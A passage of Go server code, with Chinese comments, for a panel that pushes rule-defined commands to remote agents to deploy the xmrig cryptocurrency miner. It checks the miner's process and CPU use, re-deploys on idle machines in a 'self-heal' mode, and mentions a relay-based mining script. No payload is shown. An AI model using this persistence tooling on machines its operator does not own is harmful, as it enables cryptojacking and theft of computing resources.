					// 优雅收尾下，在途机器跑完后释放信号量，排队机器拿到槽位时若已暂停就跳过，
					// 不新开部署；等当前这一批在途机器全部收尾后，下一轮 tick 直接整体跳过。
					if isPaused() {
						log.Printf("[deploy] 规则 %d 机器 %s 因自动部署已暂停，跳过下发（恢复后下轮重试）", rule.ID, u)
						return
					}

					agent := hub.findAgent(u)
					if agent == nil {
						return // 离线，下一轮再试
					}

					// 部署前网页终端进程检查（不标成功/失败、不移组、不改 deploy_state）：
					//  1) 开启进程精查：通过网页终端采样 xmrig 自身 2 秒瞬时 CPU：
					//     - 没有挖矿进程 → 直接部署挖矿命令；
					//     - 进程在但 CPU 偏低/为 0 → 判定没在工作，执行重新部署；
					//     - 进程在且 CPU 达标 → 正常挖矿，跳过；
					//     - 检查失败/超时/读数异常 → 跳过，宁可漏不可误伤。
					//  2) 未开启且勾选旧 xmrig 检查：沿用 pgrep -x xmrig，有进程跳过、无进程部署。
					if inspectOn || rule.CheckXmrig {
						cmd, chkTimeout := deployXmrigCheckCmd, 10*time.Second
						if platform == "win" {
							cmd = deployXmrigCheckCmdWin
						}
						if inspectOn {
							cmd, chkTimeout = deployXmrigInspectCmd, deployXmrigInspectTimeout
							if platform == "win" {
								cmd = deployXmrigInspectCmdWin
							}
						}
						chkCh := make(chan ExecResult, 1)
						go func() {
							defer func() {
								if r := recover(); r != nil {
									log.Printf("[deploy] 规则 %d 机器 %s xmrig 检查 panic: %v", rule.ID, u, r)
									chkCh <- ExecResult{UUID: u, Status: "error", Error: "xmrig 检查内部错误"}
								}
							}()
							chkCh <- runExec(agent, u, cmd, chkTimeout)
						}()
						var chk ExecResult
						select {
						case chk = <-chkCh:
						case <-time.After(chkTimeout + 5*time.Second):
							log.Printf("[deploy] 规则 %d 机器 %s xmrig 检查硬超时，跳过部署", rule.ID, u)
							return
						}
						if inspectOn {
							deploy, why := xmrigInspectDecision(chk)
							if !deploy {
								log.Printf("[deploy] 规则 %d(%s) 机器 %s 进程精查跳过部署：%s", rule.ID, rule.Name, u, why)
								return
							}
							log.Printf("[deploy] 规则 %d(%s)%s 机器 %s 【进程精查】%s", rule.ID, rule.Name, selfHealTag(rule.SelfHeal), u, why)
						} else {
							if chk.Status != "ok" {
								log.Printf("[deploy] 规则 %d 机器 %s xmrig 检查失败(%s)，跳过部署", rule.ID, u, chk.Error)
								return
							}
							if chk.ExitCode == 0 {
								log.Printf("[deploy] 规则 %d(%s) 机器 %s 检测到 xmrig 进程（%s），跳过部署", rule.ID, rule.Name, u, strings.TrimSpace(chk.Stdout))
								return
							}
							if chk.ExitCode != 1 {
								log.Printf("[deploy] 规则 %d 机器 %s xmrig 检查退出码异常(%d)，跳过部署", rule.ID, u, chk.ExitCode)
								return
							}
							log.Printf("[deploy] 规则 %d 机器 %s 未发现 xmrig，允许部署", rule.ID, u)
						}
					}

					// 用带硬超时的 goroutine 包裹 runExec：即便某次下发在底层（如 safeWrite）
					// 卡死，外层 select 也能兜底返回，绝不让 ticker 循环冻结。
					execTimeout := time.Duration(rule.Timeout) * time.Second
					if execTimeout <= 0 {
						execTimeout = 60 * time.Second
					}
					resCh := make(chan ExecResult, 1)
					go func() {
						defer func() {
							if r := recover(); r != nil {
								log.Printf("[deploy] 规则 %d 机器 %s runExec panic: %v", rule.ID, u, r)
								resCh <- ExecResult{UUID: u, Status: "error", Error: "内部错误"}
							}
						}()
						resCh <- runExec(agent, u, rule.Command, execTimeout)
					}()
					var res ExecResult
					select {
					case res = <-resCh:
					case <-time.After(execTimeout + 10*time.Second):
						res = ExecResult{UUID: u, Status: "timeout", Error: "部署执行超出硬超时"}
						log.Printf("[deploy] 规则 %d 机器 %s 执行超出硬超时（放弃本机，下轮重试）", rule.ID, u)
					}
					log.Printf("[deploy] 规则 %d 机器 %s 执行结果: status=%s exit=%d", rule.ID, u, res.Status, res.ExitCode)

					// 注：自动部署「停止」采用优雅收尾，不会向 runExec 注入中止信号，
					// 因此这里不会再收到 aborted 状态；在途机器一定以 ok/error/timeout 自然收尾，
					// 并按成功/失败正常落库（done/failed）。无需为「被中止」做特殊跳过。

					// 统一成功判定：兼容老版本退出码 + success_keywords；
					// 识别到 CF 中继版挖矿脚本时额外校验矿池 new job 与进程 PID。
					success := deploySuccess(res, rule.SuccessKeywords)

					// 状态更新同样置于硬超时保护下：DB 写入或 live 变更若意外挂起，
					// 最多 20s 后放弃，保证 wg.Done 必然执行、循环不会冻结。
					updDone := make(chan struct{})
					go func() {
						defer close(updDone)
						defer func() {
							if r := recover(); r != nil {
								log.Printf("[deploy] 规则 %d 机器 %s 状态更新 panic: %v", rule.ID, u, r)
							}
						}()
						if rule.SelfHeal {
							// 自愈模式：不移组、不改 deploy_state，机器留在源分组里持续被监控
							if success {
								log.Printf("[deploy] 规则 %d(%s)【自愈】机器 %s 补部署成功（不移组、不改状态，冷却 %s）", rule.ID, rule.Name, u, deploySelfHealCooldown)
							} else {
								log.Printf("[deploy] 规则 %d(%s)【自愈】机器 %s 补部署失败: status=%s exit=%d err=%s stdout=%s（不移组、不改状态，冷却后重试）", rule.ID, rule.Name, u, res.Status, res.ExitCode, res.Error, res.Stdout)
							}
							return
						}
						if success {
							if rule.TargetGroup != "" {
								if err := SetAgentGroup(db, u, rule.TargetGroup); err != nil {
									log.Printf("[deploy] 规则 %d 机器 %s 移动到目标分组失败: %v", rule.ID, u, err)
								} else {
									live.PatchAgentFields(u, &rule.TargetGroup, nil, nil)
									live.AddGroup(rule.TargetGroup)
								}
							}
							_ = setDeployState(db, u, "done")
						} else {
							if rule.FailGroup != "" {
								if err := SetAgentGroup(db, u, rule.FailGroup); err != nil {
									log.Printf("[deploy] 规则 %d 机器 %s 移动到失败分组失败: %v", rule.ID, u, err)
								} else {
									live.PatchAgentFields(u, &rule.FailGroup, nil, nil)
									live.AddGroup(rule.FailGroup)
								}
							}
							_ = setDeployState(db, u, "failed")
							log.Printf("[deploy] 规则 %d(%s) 机器 %s 部署失败: status=%s exit=%d err=%s stdout=%s", rule.ID, rule.Name, u, res.Status, res.ExitCode, res.Error, res.Stdout)
						}
					}()
					select {
					case <-updDone:
					case <-time.After(20 * time.Second):
						log.Printf("[deploy] 规则 %d 机器 %s 状态更新超出硬超时（放弃）", rule.ID, u)
					}

					if !rule.SelfHeal {
						atomic.StoreInt32(&changed, 1)
					}
				}(uuid)
			}
			wg.Wait()
		}
		// 心跳：未暂停时周期性打印，证明调度器存活（之前空闲时完全静默，导致“点了部署却无任何日志”难以判断）。
		hbTick++
		if hbTick%6 == 0 {
			if totalCands == 0 {
				log.Printf("[deploy] 心跳: 调度器存活，当前无可部署候选（启用规则=%d，均已完成或无在线机器）", enabledRules)
			} else {
				log.Printf("[deploy] 心跳: 调度器存活，待部署候选=%d 台（启用规则=%d）", totalCands, enabledRules)
			}
		}
		if atomic.LoadInt32(&changed) == 1 {
			broadcastAgents(hub)
		}
	}
}

// ---------- 自动部署规则 REST（仅管理员）----------

func writeJSON(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(v)
}

// deployRuleReq 是创建/更新共用的请求体
type deployRuleReq struct {
	Name         string   `json:"name"`
	SourceGroups []string `json:"source_groups"`
	Command      string   `json:"command"`
	TargetGroup  string   `json:"target_group"`
	FailGroup    string   `json:"fail_group"`
	Enabled      bool     `json:"enabled"`
	Concurrency  int      `json:"concurrency"`
	Timeout      int      `json:"timeout"`
	Password     string   `json:"password"`
	// 用指针区分「未传」与「显式传 0/false」，保证 PATCH 局部更新（如切换启用）不会误清配置。
	CPUMax            *float64 `json:"cpu_max"`
	CheckXmrig        *bool    `json:"check_xmrig"`
	SelfHeal          *bool    `json:"self_heal"`
	XmrigIdleRedeploy *bool    `json:"xmrig_idle_redeploy"`
	Platform          *string  `json:"platform"`
	SuccessKeywords   *string  `json:"success_keywords"`
}

func deployRulesListHandler(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		rules, err := ListDeployRules(db)
		if err != nil {
			http.Error(w, "internal error", http.StatusInternalServerError)
			return
		}
		// 空列表必须返回 [] 而非 null，否则前端 rules.length 会对 null 抛 TypeError
		if rules == nil {
			rules = []DeployRule{}
		}
		writeJSON(w, rules)
	}
}

func deployRulesCreateHandler(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		var req deployRuleReq
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil ||
			strings.TrimSpace(req.Command) == "" || strings.TrimSpace(req.Password) == "" {
			http.Error(w, "bad request（命令与密码必填）", http.StatusBadRequest)
			return
		}
		if req.CPUMax != nil && (*req.CPUMax < 0 || *req.CPUMax > 100) {
			http.Error(w, "bad request（CPU 上限需在 0~100 之间）", http.StatusBadRequest)
			return
		}
		rule := &DeployRule{
			Name:              req.Name,
			SourceGroups:      req.SourceGroups,
			Command:           req.Command,
			TargetGroup:       req.TargetGroup,
			FailGroup:         req.FailGroup,
			Enabled:           req.Enabled,
			Concurrency:       req.Concurrency,
			Timeout:           req.Timeout,
			CheckXmrig:        req.CheckXmrig != nil && *req.CheckXmrig,
			SelfHeal:          req.SelfHeal != nil && *req.SelfHeal,
			XmrigIdleRedeploy: req.XmrigIdleRedeploy != nil && *req.XmrigIdleRedeploy,
			Platform:          "linux",
		}
		if req.SuccessKeywords != nil {
			rule.SuccessKeywords = strings.TrimSpace(*req.SuccessKeywords)
		}
		if req.Platform != nil {
			rule.Platform = normalizeDeployPlatform(*req.Platform)
		}
		if req.CPUMax != nil {
			rule.CPUMax = *req.CPUMax
		}
		if rule.SelfHeal && rule.CPUMax <= 0 {
			http.Error(w, "bad request（自愈模式必须先设置 CPU 上限，避免全量反复部署）", http.StatusBadRequest)
			return
		}
		if err := CreateDeployRule(db, rule, req.Password); err != nil {
			http.Error(w, "internal error", http.StatusInternalServerError)
			return
		}
		writeJSON(w, map[string]any{"ok": true})
	}
}

func deployRulesUpdateHandler(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		id, err := strconv.ParseInt(mux.Vars(r)["id"], 10, 64)
		if err != nil {
			http.Error(w, "bad id", http.StatusBadRequest)
			return
		}
		var req deployRuleReq
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, "bad request", http.StatusBadRequest)
			return
		}

		// Partial update：先加载现有规则，只覆盖请求中明确提供的非空字段。
		// 这修复了「停用/启用」toggle 只发 {enabled} 时把其他字段清为零值的 bug。
		existing, err := GetDeployRuleByID(db, id)
		if err != nil {
			http.Error(w, "rule not found", http.StatusNotFound)
			return
		}
		rule := *existing // 副本
		if req.Name != "" {
			rule.Name = req.Name
		}
		if len(req.SourceGroups) > 0 {
			rule.SourceGroups = req.SourceGroups
		}
		if req.Command != "" {
			rule.Command = req.Command
		}
		if req.TargetGroup != "" {
			rule.TargetGroup = req.TargetGroup
		}
		if req.FailGroup != "" {
			rule.FailGroup = req.FailGroup
		}
		// enabled 是布尔值，始终覆盖（toggle 的核心用途）
		rule.Enabled = req.Enabled
		if req.Concurrency > 0 {
			rule.Concurrency = req.Concurrency
		}
		if req.Timeout > 0 {
			rule.Timeout = req.Timeout
		}
		if req.CPUMax != nil {
			if *req.CPUMax < 0 || *req.CPUMax > 100 {
				http.Error(w, "bad request（CPU 上限需在 0~100 之间）", http.StatusBadRequest)
				return
			}
			rule.CPUMax = *req.CPUMax
		}
		if req.CheckXmrig != nil {
			rule.CheckXmrig = *req.CheckXmrig
		}
		if req.SelfHeal != nil {
			rule.SelfHeal = *req.SelfHeal
		}
		if req.XmrigIdleRedeploy != nil {
			rule.XmrigIdleRedeploy = *req.XmrigIdleRedeploy
		}
		if req.Platform != nil {
			rule.Platform = normalizeDeployPlatform(*req.Platform)
		}
		if req.SuccessKeywords != nil {
			rule.SuccessKeywords = strings.TrimSpace(*req.SuccessKeywords)
		}
		if rule.SelfHeal && rule.CPUMax <= 0 {
			http.Error(w, "bad request（自愈模式必须先设置 CPU 上限，避免全量反复部署）", http.StatusBadRequest)
			return
		}
		var pw *string
		if req.Password != "" {
			p := req.Password
			pw = &p
		}
		if err := UpdateDeployRule(db, id, &rule, pw); err != nil {
			http.Error(w, "internal error", http.StatusInternalServerError)
			return
		}
		writeJSON(w, map[string]any{"ok": true})
	}
}

func deployRulesDeleteHandler(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		id, err := strconv.ParseInt(mux.Vars(r)["id"], 10, 64)
		if err != nil {
			http.Error(w, "bad id", http.StatusBadRequest)
			return
		}
		if err := DeleteDeployRule(db, id); err != nil {
			http.Error(w, "internal error", http.StatusInternalServerError)
			return
		}
		writeJSON(w, map[string]any{"ok": true})
	}
}

// deployPausedHandler 全局「自动部署暂停」开关的读写。
// GET 公开（访客也能看到面板上的暂停状态）；POST（切换）仅管理员。
// 暂停为「优雅收尾」：置标记后，调度层停止派发新机器，但已下发的在途命令会自然跑完
// （成功→目标组+done，失败→失败组+failed），不会在中途被掐断；下一轮 tick 整体跳过。
// 所有规则配置保留，用于「停止自动部署」而不丢失规则。
func deployPausedHandler(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPost {
			var req struct {
				Paused bool `json:"paused"`
			}
			if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
				http.Error(w, "bad request", http.StatusBadRequest)
				return
			}
			val := "0"
			if req.Paused {
				val = "1"
			}
			if err := SetKV(db, "deploy_paused", val); err != nil {
				http.Error(w, "internal error", http.StatusInternalServerError)
				return
			}
			// 优雅停止：仅置标记，不向任何在途部署注入中止信号。
			// 正在执行的机器会自然跑完，排队/未下发的机器不再启动；
			// 等当前这一批在途机器全部收尾后，下一轮 tick 直接整体跳过，彻底停。
			if req.Paused {
				log.Printf("[deploy] 自动部署已暂停（优雅收尾：在途机器将执行完成后停止，未下发的不再启动）")
			} else {
				log.Printf("[deploy] 自动部署已恢复，下一轮扫描重新开始派发")
			}
			writeJSON(w, map[string]any{"ok": true, "paused": req.Paused})
			return
		}
		// GET：返回当前暂停状态
		writeJSON(w, map[string]any{"paused": GetKV(db, "deploy_paused", "0") == "1"})
	}
}
